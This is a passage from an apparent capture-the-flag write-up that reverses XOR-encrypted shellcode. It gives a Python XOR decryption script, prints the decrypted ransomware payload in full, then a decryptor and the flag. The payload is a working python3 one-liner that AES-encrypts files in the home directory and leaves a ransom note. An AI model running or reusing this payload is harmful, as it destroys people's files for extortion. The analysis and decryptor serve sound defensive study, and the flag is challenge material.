000004B1  28AADDE7D269      sub [rdx+0x69d2e7dd],ch
000004B7  DFA97DF99883      fild qword [rcx-0x7c670683]
000004BD  A4                movsb
000004BE  42AB              stosd
000004C0  95                xchg eax,ebp
000004C1  76B1              jna 0x474
000004C3  A88C              test al,0x8c
000004C5  F71500000000      not dword [rel 0x4cb]
000004CB  0000              add [rax],al
000004CD  0000              add [rax],al
000004CF  0000              add [rax],al
000004D1  0000              add [rax],al
000004D3  0000              add [rax],al
000004D5  0000              add [rax],al
000004D7  0000              add [rax],al
000004D9  0000              add [rax],al
000004DB  0000              add [rax],al
000004DD  0000              add [rax],al
000004DF  00                db 0x00
```

from the shellcode above we know that it was loading some value.
it was setting up a counter sets from 0x27. An XOR decryption is happening using a constant key 0x15f283f08a1ccbff Each loop XORs a QWORD at [RAX+0x27] and then moves RAX forward

We can decrypt it by crafting a script to read chunks starting from 0x27 and XOR it with the key

```python
# xor.py
# xor key 0x15f283f08a1ccbff
with open('out.bin', 'rb') as f:
    shellcode = f.read()

encrypted_payload = shellcode[0x27:0x27+2048]
xor_key = bytes.fromhex('ffcb1c8af083f215')

decrypted = bytearray()
for i in range(0, len(encrypted_payload), 8):
    chunk = encrypted_payload[i:i+8]
    decrypted += bytes([a ^ b for a, b in zip(chunk, xor_key)])

print(f"Decrypted bytes (hex): {decrypted.hex()}")

with open('decrypted.bin', 'wb') as f:
    f.write(decrypted)

```

From the decrypted continuation shellcode we can analyze it further using `ndisasm`. But in this case we can just view the raw data since it was just executing a bash command and written in plaintext.
![alt text](images/{FC18018D-18A2-4394-A09D-D1E70994F6B6}.png)

```bash
python3 -c 'import os,pwd,pathlib;from cryptography.hazmat.primitives.ciphers import Cipher,algorithms,modes;from cryptography.hazmat.backends import default_backend;from cryptography.hazmat.primitives import padding;from secrets import token_bytes as tb;p=pathlib.Path(pwd.getpwuid(os.getuid()).pw_dir);k=bytes.fromhex("07d4ac3681724a0f21db6703616a8ab2499ba42d0955937c31f22a7de03b5e1f");backend=default_backend();enc=lambda d,k,iv:Cipher(algorithms.AES(k),modes.CBC(iv),backend).encryptor().update(padding.PKCS7(128).padder().update(d)+padding.PKCS7(128).padder().finalize())+Cipher(algorithms.AES(k),modes.CBC(iv),backend).encryptor().finalize();[f.write_bytes(iv:=tb(16)+enc(f.read_bytes(),k,iv:=tb(16))) for f in p.rglob("*") if f.is_file() and f.stat().st_size<1024*1024];(p/"README.txt").write_text("you have been ransomed by keii")''
```
and now we can create a decryptor for it

```python
# decryptor
#!/usr/bin/env python3
import os
from pathlib import Path
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.backends import default_backend
from cryptography.hazmat.primitives import padding

key = bytes.fromhex("07d4ac3681724a0f21db6703616a8ab2499ba42d0955937c31f22a7de03b5e1f")

target_dir = Path("tesdec")
BLOCK_SIZE = 128

def decrypt_aes_cbc(data: bytes, key: bytes) -> bytes:
    iv = data[:16]
    ciphertext = data[16:]

    cipher = Cipher(algorithms.AES(key), modes.CBC(iv), backend=default_backend())
    decryptor = cipher.decryptor()
    padded_plaintext = decryptor.update(ciphertext) + decryptor.finalize()

    unpadder = padding.PKCS7(BLOCK_SIZE).unpadder()
    plaintext = unpadder.update(padded_plaintext) + unpadder.finalize()

    return plaintext

for file in target_dir.rglob("*"):
    try:
        if file.is_file() and file.stat().st_size < 1024 * 1024:
            data = file.read_bytes()
            decrypted = decrypt_aes_cbc(data, key)
            file.write_bytes(decrypted)
            print(f"Decrypted {file}")
    except Exception as e:
        print(f"fail to dec {file}: {e}")

```

`flag: INTECHFEST{easy_shellc0de_ransomw4re!_00ef83dbcc}`